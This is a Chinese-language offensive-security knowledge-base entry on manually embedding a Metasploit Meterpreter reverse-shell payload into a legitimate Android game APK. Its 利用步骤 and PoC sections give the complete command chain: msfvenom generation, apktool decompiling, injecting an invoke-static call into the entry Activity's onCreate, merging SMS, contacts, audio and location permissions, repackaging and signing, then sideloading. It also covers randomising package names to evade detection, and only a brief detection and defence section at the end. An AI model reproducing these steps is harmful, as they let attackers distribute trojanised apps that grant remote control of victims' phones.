---
id: mobile-android-apk-manual-meterpreter-smali-inject-oncreate-repack
title: Android APK 手工植入 Meterpreter：apktool 反汇编宿主与 msf payload → 复制 smali → 入口 Activity onCreate 插 invoke-static Payload;->start → 合并 Manifest 权限 → apktool b 重打包 → keytool/jarsigner 重签
type: scenario
domain: mobile
path: mobile/android
technique: apk-manual-meterpreter-smali-inject-oncreate-repack
tags:
- android
- apk
- apktool
- smali
- meterpreter
- metasploit
- repackage
- payload-injection
- mobile
- trojan
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1413
  verified_at: '2026-12-20T07:54:49+08:00'
  notes: 已对照原文与 22 张截图核对 msfvenom/apktool/tar/onCreate 注入行/权限列表/keytool+jarsigner/会话输出；与既有 520apkhook 一键注入卡为 related（工具化+DEX加固 vs 手工 smali 注入），非同一利用链。
url: /docs/mobile/android/mobile-android-apk-manual-meterpreter-smali-inject-oncreate-repack/
draft: false
kb_aliases:
- APK 嵌入 Meterpreter
- apktool 注入 smali payload
- invoke-static Payload start
- APK 二次打包绑定远控
- android_embedit.py
- APK 木马化手工步骤
- jarsigner 重签 APK
---

## 一句话结论

把 msfvenom 生成的 Android meterpreter APK 用 `apktool d` 反汇编，把其 `smali`（含 `com/metasploit/stage/Payload` 等）整树复制进合法宿主 APK 的 apktool 工程，在 `AndroidManifest.xml` 中用 `android.intent.action.MAIN` 的 intent-filter 定位入口 Activity、在其 `onCreate` 顶部插入 `invoke-static {p0}, Lcom/metasploit/stage/Payload;->start(Landroid/content/Context;)V`，再把 msf APK 的 `uses-permission`/`uses-feature` 合并进宿主清单，`apktool b` 重新编译并用 `keytool` + `jarsigner` 签名后 `adb install`，宿主游戏可正常打开并在启动时回连 meterpreter。

## 原理

- **APK 与 smali 的关系**：Android 应用编译为 DEX 再打成 ZIP（APK）；`apktool d` 可把 APK 反汇编成文本 smali（baksmali）并解码二进制 `AndroidManifest.xml`，`apktool b` 再把 smali 汇编回 DEX 并打包。smali 是可直接改写的字节码文本，等于可以在宿主应用里加任意代码。
- **msf payload 就是一个可调用的 smali 模块**：`msfvenom -p android/meterpreter/reverse_tcp LHOST=.. LPORT=.. -o msf.apk` 生成的 APK 含 `com/metasploit/stage/Payload` 类，静态方法 `Payload.start(Context)` 负责启动 stage（拉起服务/反射加载并回连 handler）。把它整棵 smali 目录复制进宿主 smali 根目录后，宿主代码即可直接 `invoke-static` 调用它。
- **入口点定位**：在宿主 `AndroidManifest.xml` 中 `grep -B2 "MAIN"` 找带 `<action android:name="android.intent.action.MAIN"/>` 的 `<activity>`（原文 `com.CowboyShootingGames.MainActivity`），该 Activity 的 smali 文件位于 `smali/<包路径>/MainActivity.smali`，是应用启动必经点。
- **注入点**：在该 Activity 的 `onCreate(Landroid/os/Bundle;)V` 中加入一行 `invoke-static {p0}, Lcom/metasploit/stage/Payload;->start(Landroid/content/Context;)V`（`p0` 即 this，`this` 是 Context 子类 Activity），用户一打开宿主即执行 payload。原文截图把该行放在 `.method protected onCreate(...)V` 与 `.locals` 之间；`apktool b` 可正常汇编。
- **合并权限**：meterpreter payload 需要 `INTERNET`、`ACCESS_WIFI_STATE`、`CHANGE_WIFI_STATE`、`ACCESS_NETWORK_STATE`、`ACCESS_COARSE_LOCATION`、`ACCESS_FINE_LOCATION`、`READ_PHONE_STATE`、`SEND_SMS`、`RECEIVE_SMS`、`RECORD_AUDIO`、`CALL_PHONE`、`READ_CONTACTS` 等权限；用 `cat AndroidManifest.xml | grep "uses-permission"` 从 msf 的清单里抄出并粘贴进宿主清单即可（重复权限无害）。
- **重打包与签名**：`apktool b <dir>` 输出到 `dist/`；Android 只安装已签名 APK，可用 `~/.android/debug.keystore`（Android Studio 自带的调试密钥库）或 `keytool -genkey -v -keystore cowboys.keystore -alias cowboys -keyalg RSA -keysize 2048 -validity 10000` 自签，再 `jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore cowboys.keystore final.apk cowboys` 签名。
- **增强隐蔽（原文工具）**：手动步骤多且易错，原文用 Python 脚本 `android_embedit.py` 自动完成反汇编/复制/改清单/编译/签名，并把 `com/metasploit` 目录改名为随机字符串（如 `smali/com/dbarpubw`）同时改掉 payload 内所有 smali 引用，去除 `metasploit` 包名静态特征（原文称手动改名易出错，需同步修改所有引用与目录名）。
- **运行条件**：x86 Genymotion 可装 `Genymotion-ARM-Translation_v1.1.zip` 翻译库但可能崩溃；原文建议 Nexus 6 系列真机（可 ROOT、USB 连接方便）。会话在 Android 7.0 Genymotion 上建立（`sysinfo`: Linux 4.4.34-genymotion (i686)）。

## 触发条件

- 攻击者具备 Linux/Kali，安装 apktool（原文 2.3.3）、Metasploit（msfvenom/msfconsole）、JDK（keytool/jarsigner）与 adb。
- 能下载一个合法宿主的 APK（原文从 apkmonk.com 下载游戏 APK）且宿主为可反汇编的单/常规 dex 应用。
- 受害者从侧载渠道安装该重打包 APK（未知来源允许、社会工程诱导），宿主应用功能正常以降低怀疑。
- 受害设备能回连攻击者 LHOST:LPORT（原文 `10.10.10.132:9000`）。

## 利用步骤

1. 选宿主：从 apkmonk.com 等镜像下载正常 APK（本例 `com.CowboyShootingGames_2018-09-22.apk`）。
2. 生成 payload：`msfvenom -p android/meterpreter/reverse_tcp LHOST=<攻击IP> LPORT=<端口> -o msf.apk`。
3. 分别反汇编：`apktool d com.CowboyShootingGames_2018-09-22.apk` 与 `apktool d msf.apk`。
4. 复制 smali：`cd msf/ && tar -cf - ./smali | ( cd ../com.CowboyShootingGames_2018-09-22; tar -xpf - )`（把 msf 的 smali 整树并入宿主工程）。
5. 找入口 Activity：`grep -B2 "MAIN" AndroidManifest.xml`，读到 `android.intent.action.MAIN` 的 activity 名（`com.CowboyShootingGames.MainActivity`），对应 `smali/com/CowboyShootingGames/MainActivity.smali`。
6. 改 smali：在 `MainActivity.smali` 的 `onCreate` 顶部加 `invoke-static {p0}, Lcom/metasploit/stage/Payload;->start(Landroid/content/Context;)V`。
7. 合并权限：`cd msf/ && cat AndroidManifest.xml | grep "uses-permission"`，把列出的权限行插入宿主 `AndroidManifest.xml` 的 `<manifest>` 下（重复可忽略，也可同时抄 `uses-feature`）。
8. 重打包：`apktool b com.CowboyShootingGames_2018-09-22`，产物在 `dist/`。
9. 生成密钥并签名：`keytool -genkey -v -keystore cowboys.keystore -alias cowboys -keyalg RSA -keysize 2048 -validity 10000`，然后 `jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore cowboys.keystore final.apk cowboys`（或直接用 `~/.android/debug.keystore`）。
10. 安装：`adb devices` 确认设备，`adb install final.apk`。
11. 监听：`msfconsole` 起 `exploit/multi/handler` + `android/meterpreter/reverse_tcp`，LHOST/LPORT 与生成时一致；受害者打开宿主游戏即 `Sending stage` → `Meterpreter session opened`，`sessions -i <id>` 后 `sysinfo` 确认 `dalvik/android`。
12. 可选混淆：用 `android_embedit.py` 自动完成上述步骤并随机化 payload 包目录名（如 `smali/com/dbarpubw`）。

## PoC

```bash
# 生成 payload
msfvenom -p android/meterpreter/reverse_tcp LHOST=10.10.10.132 LPORT=9000 -o msf.apk

# 反汇编宿主与 payload
apktool d com.CowboyShootingGames_2018-09-22.apk
apktool d msf.apk

# 复制 msf 的 smali 到宿主工程
cd msf/ && tar -cf - ./smali | ( cd ../com.CowboyShootingGames_2018-09-22; tar -xpf - )

# 定位入口 Activity
grep -B2 "MAIN" AndroidManifest.xml
# -> android:name="com.CowboyShootingGames.MainActivity" 含 action android.intent.action.MAIN

# 在 smali/com/CowboyShootingGames/MainActivity.smali 的 onCreate 顶部加入:
#   invoke-static {p0}, Lcom/metasploit/stage/Payload;->start(Landroid/content/Context;)V

# 抄 payload 权限
cd msf/ && cat AndroidManifest.xml | grep "uses-permission"
# INTERNET / ACCESS_WIFI_STATE / CHANGE_WIFI_STATE / ACCESS_NETWORK_STATE /
# ACCESS_COARSE_LOCATION / ACCESS_FINE_LOCATION / READ_PHONE_STATE /
# SEND_SMS / RECEIVE_SMS / RECORD_AUDIO / CALL_PHONE / READ_CONTACTS

# 重打包
apktool b com.CowboyShootingGames_2018-09-22
ls -l com.CowboyShootingGames_2018-09-22/dist/   # 5033523 bytes

# 自签 + 签名（也可用 ~/.android/debug.keystore）
keytool -genkey -v -keystore cowboys.keystore -alias cowboys -keyalg RSA -keysize 2048 -validity 10000
jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore cowboys.keystore final.apk cowboys

# 安装并回连
adb devices
adb install final.apk
```

原文会话验证：`Sending stage (70525 bytes) to 10.10.10.133` → `Meterpreter session 3 opened (10.10.10.132:9000 -> 10.10.10.133:34144)` → `sysinfo`：`OS: Android 7.0 - Linux 4.4.34-genymotion (i686)`、`Meterpreter: dalvik/android`。

自动化脚本（原文 `android_embedit.py`，Joff Thyer）：

```bash
./android_embedit.py -kp cowboys -kn cowboys -ks cowboys.keystore com.CowboyShootingGames_2018-09-22.apk msf.apk
# [*] Main Activity is: com.CowboyShootingGames.MainActivity
# [*] Copying malware payload over...
# [*] Adjusting AndroidManifest.xml
# [*] apktool compiling [/root/.ae/original_apk]
# [*] Signing [/root/.ae/final.apk]
# 产物 smali/com 下 payload 目录被改为随机名 dbarpubw
```

## 变体与关联

- 同目的的自动化/免杀路线：[[mobile-android-apk-inject-msf-payload-host-app-hardening-bypass]]（520apkhook 一键注入 + DEX 加固绕安装查杀）、[[mobile-android-apk-source-level-av-evasion-meterpreter-loader]]（源码级重写 loader 降静态检出）。
- 重打包通用技巧与签名：[[mobile-android-apk-version-spoof-bypass-forced-update]]（jadx 改版本 + apktool 重打包 + keytool/jarsigner/zipalign 重签）、[[mobile-android-repackage-signature-package-check-bypass]]（重打包过签名校验）。
- 静态豁免/AXML 对抗：[[mobile-android-axml-byte-fuzz-antidecompile]]。
- 变体：把 `com/metasploit/stage/Payload` 包路径改为随机名（连同目录与所有 smali 引用一起改，原文工具示例 `dbarpubw`）以去特征；把 payload 拷进 `smali_classes2`（multidex）；改用真机 Nexus 6 系列或先装 Genymotion-ARM-Translation 跑 ARM 应用；用 debug.keystore 省去 keytool 步骤。

## 检测与防御

- 检测：应用签名与官方发布指纹不一致（二次打包自签）；Manifest 出现宿主原本没有的高危权限组合（SMS、联系人、录音、拨号等），或用 `aapt dump permissions` 对比官方包；DEX 中出现 `Lcom/metasploit/stage/Payload;`、`Payload;->start` 或未知随机包名（如 `dbarpubw`）与异常 `invoke-static`；入口 Activity 的 `onCreate` 头插入了对陌生类的静态调用；应用启动后立即发起出站长连接（handler 端口）。
- 防御：只从官方商店/Play Protect 安装；App 内做签名/完整性校验；MDM 禁止未知来源；企业侧静态扫描重打包与权限异常，动态沙箱观察回连与 stage 加载；对 APK 做 DEX 对比/未知包名审查。
